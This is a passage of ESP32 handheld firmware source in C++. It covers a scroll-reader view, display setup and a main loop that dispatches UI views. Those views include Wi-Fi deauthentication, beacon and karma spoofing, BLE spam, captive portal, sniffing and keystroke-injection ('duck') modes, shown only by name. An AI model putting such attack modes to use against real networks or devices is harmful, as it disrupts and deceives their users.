  if (mk && !m_prev) { g_rd_mode ^= 1; g_ui_dirty = true; }
  m_prev = mk;

  // [ ] edges: speed down / up
  static bool lb_prev = false, rb_prev = false;
  bool lb = held_has(h, n, '[');
  if (lb && !lb_prev && g_rd_speed_i > 0) { g_rd_speed_i--; g_ui_dirty = true; }
  lb_prev = lb;
  bool rb = held_has(h, n, ']');
  if (rb && !rb_prev && g_rd_speed_i < 7) { g_rd_speed_i++; g_ui_dirty = true; }
  rb_prev = rb;

  // manual hold: ; up/back, . down/forward. Instant notch on press for a
  // snappy feel, then evenly paced. Manual overrides auto while held.
  static bool fwd_prev = false, back_prev = false;
  bool fwd_hold  = held_has(h, n, '.');
  bool back_hold = held_has(h, n, ';');
  float rate = RD_RATE[g_rd_speed_i];

  if (fwd_hold || back_hold) {
    bool forward = fwd_hold;                      // forward wins if both held
    bool edge = forward ? (!fwd_prev) : (!back_prev);
    if (edge) { reader_step(forward); g_rd_acc = 0; }   // instant first notch
    else {
      g_rd_acc += rate;
      if (g_rd_acc >= 1.0f) { reader_step(forward); g_rd_acc -= 1.0f; }
    }
  } else if (g_rd_auto) {
    g_rd_acc += rate;
    if (g_rd_acc >= 1.0f) {
      reader_step(true);
      if (g_rd_mode == 0) g_rd_acc -= 1.0f;       // wheel keeps the remainder
      else                g_rd_acc  = 0;          // key = one clean tap
    }
  } else {
    g_rd_acc = 0;
  }
  fwd_prev = fwd_hold;
  back_prev = back_hold;

  // auto-blank after idle: kills the backlight to save battery; hands-free
  // scrolling continues in the dark. Any key (handled above) wakes it.
  if (!g_rd_blank && g_blank_sec > 0 &&
      (now - g_rd_last_act) >= pdMS_TO_TICKS((uint32_t)g_blank_sec * 1000)) {
    reader_blank();
  }
}

static void draw_reader() {
  if (g_rd_blank) return;   // screen is off; skip the SPI push entirely
  canvas.fillSprite(C_BG);
  char t[24]; snprintf(t, sizeof(t), "%s READER", xport_name());
  draw_statusbar(t);
  draw_conn_chip();
  canvas.setFont(&fonts::Font2);

  int y = LIST_Y + 20;
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_DIM, C_BG);
  char l1[24]; snprintf(l1, sizeof(l1), "MODE %s", g_rd_mode ? "KEY" : "WHEEL");
  canvas.drawString(l1, 10, y);
  canvas.setTextDatum(textdatum_t::top_right);
  canvas.setTextColor(C_ACCENT, C_BG);
  char sb[16]; snprintf(sb, sizeof(sb), "SPD %s", RD_SPDNAME[g_rd_speed_i]);
  canvas.drawString(sb, W - 10, y);

  int py = y + 24;
  bool on = g_rd_auto;
  canvas.fillRoundRect(10, py, W - 20, 26, 6, on ? C_ACCENT : C_SELBG);
  canvas.setTextDatum(textdatum_t::middle_center);
  canvas.setTextColor(on ? C_BG : C_DIM, on ? C_ACCENT : C_SELBG);
  canvas.drawString(on ? "AUTO-SCROLL ON" : "paused", W / 2, py + 13);

  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("SPACE auto   ; up   . down", 10, py + 34);
  canvas.drawString("[ ] speed  m mode  b dark", 10, py + 50);

  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.drawString("` exit", 10, H - 4);
  canvas.pushSprite(LMARGIN, 0);
}

extern "C" void app_main(void) {
  esp_err_t e = nvs_flash_init();
  if (e == ESP_ERR_NVS_NO_FREE_PAGES || e == ESP_ERR_NVS_NEW_VERSION_FOUND) {
    nvs_flash_erase();
    nvs_flash_init();
  }

  display.begin();
  display.setRotation(1);
  display.setBrightness(g_brightness);
  display.fillScreen(0);  // black out the physical strip left of the sprite (x<LMARGIN)
  init_palette();
  canvas.setColorDepth(8);     // 8bpp/rgb332: ~32KB sprite vs 65KB at 16bpp (no images on UI)
  canvas.createSprite(W, H);   // grab the big contiguous block before BLE

  kb_init();
  batt_init();
  nvs_load();
  apply_power();
  if (g_pm_result != ESP_OK) g_power_save = false;

  boot_splash();

  // BLE is OFF at boot; it starts only when you enter BLE > Control.

  g_stack[0] = &root_menu;
  g_depth = 0;

  temp_init();
  temp_sample();
  batt_sample();
  uint32_t last_batt = xTaskGetTickCount();
  uint32_t last_temp = last_batt;
  draw_menu(cur(), (float)cur()->sel);

  AppView last_draw_view = VIEW_MENU;
  uint32_t last_dynamic_draw = xTaskGetTickCount();
  while (true) {
    // periodic battery
    uint32_t now = xTaskGetTickCount();
    // Universal LocalServe RAM-reclaim: once any device has hit the HTTP server,
    // free the ~63KB canvas sprite and power down the display to hand contiguous
    // RAM to TLS/proxy. Exit is a physical restart (clean boot restores everything).
    if (!g_display_off && ls_http_running() && ls_http_served()) {
      canvas.deleteSprite();
      display.fillScreen(0);
      display.setBrightness(0);
      display.sleep();
      g_display_off = true;
    }
    if (g_display_off) { vTaskDelay(pdMS_TO_TICKS(100)); continue; }
    bool batt_tick = false;
    if (now - last_batt >= pdMS_TO_TICKS(2000)) {
      batt_sample();
      last_batt = now;
      batt_tick = true;
    }
    bool temp_tick = false;
    if (g_temp_on && now - last_temp >= pdMS_TO_TICKS(g_temp_sec * 1000)) {
      temp_sample();
      last_temp = now;
      temp_tick = true;
    }
    int new_ble = bhid_active() ? (bhid_connected() ? 2 : 1) : 0;
    bool ble_changed = (new_ble != g_ble_state);
    g_ble_state = new_ble;
    int new_usb = uhid_active() ? (uhid_connected() ? 2 : 1) : 0;
    bool usb_changed = (new_usb != g_usb_state);
    g_usb_state = new_usb;

    AppView drawing_view = g_view;
    bool redraw = drawing_view != last_draw_view || batt_tick || temp_tick ||
                  ble_changed || usb_changed;
    if ((drawing_view == VIEW_HOTSPOT || drawing_view == VIEW_CAPTIVE ||
         drawing_view == VIEW_SNIFF || drawing_view == VIEW_WIFISTAT ||
         drawing_view == VIEW_DEAUTH || drawing_view == VIEW_STAPICK ||
         drawing_view == VIEW_BLESPAM || drawing_view == VIEW_BEACON ||
         drawing_view == VIEW_KARMA || drawing_view == VIEW_IR ||
         drawing_view == VIEW_OLED || drawing_view == VIEW_TOF ||
         drawing_view == VIEW_MPU || drawing_view == VIEW_TBOT) &&
        now - last_dynamic_draw >= pdMS_TO_TICKS(1000)) redraw = true;
    switch (g_view) {
      case VIEW_MENU: {
        char k = kb_poll();
        bool dirty = redraw;
        if (k) {
          Menu* m = cur();
          switch (k) {
            case ';': move_sel(m, -1); dirty = true; break;
            case '.': move_sel(m, +1); dirty = true; break;
            case '/':
            case '\n':
            case '\r': enter_item(m); dirty = true; break;
            case ',': if (g_depth > 0) g_depth--; dirty = true; break;
            case '`': g_depth = 0; dirty = true; break;
            default: break;
          }
          sync_radios();
          sync_storage();
          sync_wifi();
          sync_localserve();
          sync_ir();
          sync_servo();
        }
        if (g_anim_menu && (g_anim_menu != cur() || g_view != VIEW_MENU || !g_anim_on))
          g_anim_menu = NULL;
        float accent = (float)cur()->sel;
        if (g_anim_menu) {
          TickType_t elapsed = xTaskGetTickCount() - g_anim_start;
          const TickType_t duration = pdMS_TO_TICKS(80);
          if (elapsed >= duration) g_anim_menu = NULL;
          else accent = g_anim_from + (accent - g_anim_from) * ((float)elapsed / duration);
          dirty = true;
        }
        if (dirty && g_view == VIEW_MENU) draw_menu(cur(), accent);
        break;
      }
      case VIEW_MSG: {
        char k = kb_poll();
        if (k == ',' || k == '`') { g_view = VIEW_MENU; g_last = k; }
        else if (redraw || g_ui_dirty) draw_msg();
        break;
      }
      case VIEW_KB: tick_kb(); if (g_view == VIEW_KB && (redraw || g_ui_dirty)) draw_kb_screen(); break;
      case VIEW_MOUSE: tick_mouse(); if (g_view == VIEW_MOUSE && (redraw || g_ui_dirty)) draw_mouse_screen(); break;
      case VIEW_PAD: tick_pad(); if (g_view == VIEW_PAD && (redraw || g_ui_dirty)) draw_pad_screen(); break;
      case VIEW_FILES: tick_files(); if (g_view == VIEW_FILES && (redraw || g_ui_dirty)) draw_files(); break;
      case VIEW_FILEACT: tick_fileact(); if (g_view == VIEW_FILEACT && (redraw || g_ui_dirty)) draw_fileact(); break;
      case VIEW_TEXTIN: tick_textin(); if (g_view == VIEW_TEXTIN && (redraw || g_ui_dirty)) draw_textin(); break;
      case VIEW_CONFIRM: tick_confirm(); if (g_view == VIEW_CONFIRM && (redraw || g_ui_dirty)) draw_confirm(); break;
      case VIEW_DUCK: tick_duck(); if (g_view == VIEW_DUCK && (redraw || g_ui_dirty)) draw_duck(); break;
      case VIEW_DUCKRUN: tick_duckrun(); if (g_view == VIEW_DUCKRUN && (redraw || g_ui_dirty)) draw_duckrun(); break;
      case VIEW_WIFISCAN: tick_wifiscan(); if (g_view == VIEW_WIFISCAN && (redraw || g_ui_dirty)) draw_wifiscan(); break;
      case VIEW_WIFISTAT: tick_wifistat(); if (g_view == VIEW_WIFISTAT && (redraw || g_ui_dirty)) draw_wifistat(); break;
      case VIEW_HOTSPOT: tick_hotspot(); if (g_view == VIEW_HOTSPOT && (redraw || g_ui_dirty)) draw_hotspot(); break;
      case VIEW_CAPPICK: tick_cappick(); if (g_view == VIEW_CAPPICK && (redraw || g_ui_dirty)) draw_cappick(); break;
      case VIEW_CAPTIVE: tick_captive(); if (g_view == VIEW_CAPTIVE && (redraw || g_ui_dirty)) draw_captive(); break;
      case VIEW_SNIFF: tick_sniff(); if (g_view == VIEW_SNIFF && (redraw || g_ui_dirty)) draw_sniff(); break;
      case VIEW_STAPICK: tick_stapick(); if (g_view == VIEW_STAPICK && (redraw || g_ui_dirty)) draw_stapick(); break;
      case VIEW_DEAUTH: tick_deauth(); if (g_view == VIEW_DEAUTH && (redraw || g_ui_dirty)) draw_deauth(); break;
      case VIEW_BLESPAM: tick_blespam(); if (g_view == VIEW_BLESPAM && (redraw || g_ui_dirty)) draw_blespam(); break;
      case VIEW_BEACON: tick_beacon(); if (g_view == VIEW_BEACON && (redraw || g_ui_dirty)) draw_beacon(); break;
      case VIEW_KARMA: tick_karma(); if (g_view == VIEW_KARMA && (redraw || g_ui_dirty)) draw_karma(); break;
      case VIEW_IR: tick_ir(); if (g_view == VIEW_IR && (redraw || g_ui_dirty)) draw_ir(); break;
      case VIEW_SERVO: tick_servo(); if (g_view == VIEW_SERVO && (redraw || g_ui_dirty)) draw_servo(); break;
      case VIEW_OLED: tick_oled(); if (g_view == VIEW_OLED && (redraw || g_ui_dirty)) draw_oled(); break;
      case VIEW_TOF: tick_tof(); if (g_view == VIEW_TOF && (redraw || g_ui_dirty)) draw_tof(); break;
      case VIEW_MPU: tick_mpu(); if (g_view == VIEW_MPU && (redraw || g_ui_dirty)) draw_mpu(); break;
      case VIEW_TBOT: tick_tbot(); if (g_view == VIEW_TBOT && (redraw || g_ui_dirty)) draw_tbot(); break;
      case VIEW_READER: tick_reader(); if (g_view == VIEW_READER && (redraw || g_ui_dirty)) draw_reader(); break;
      default: break;
    }
    if (redraw || g_ui_dirty) last_dynamic_draw = now;
    last_draw_view = drawing_view;
    g_ui_dirty = false;
    vTaskDelay(pdMS_TO_TICKS(16));
  }
}
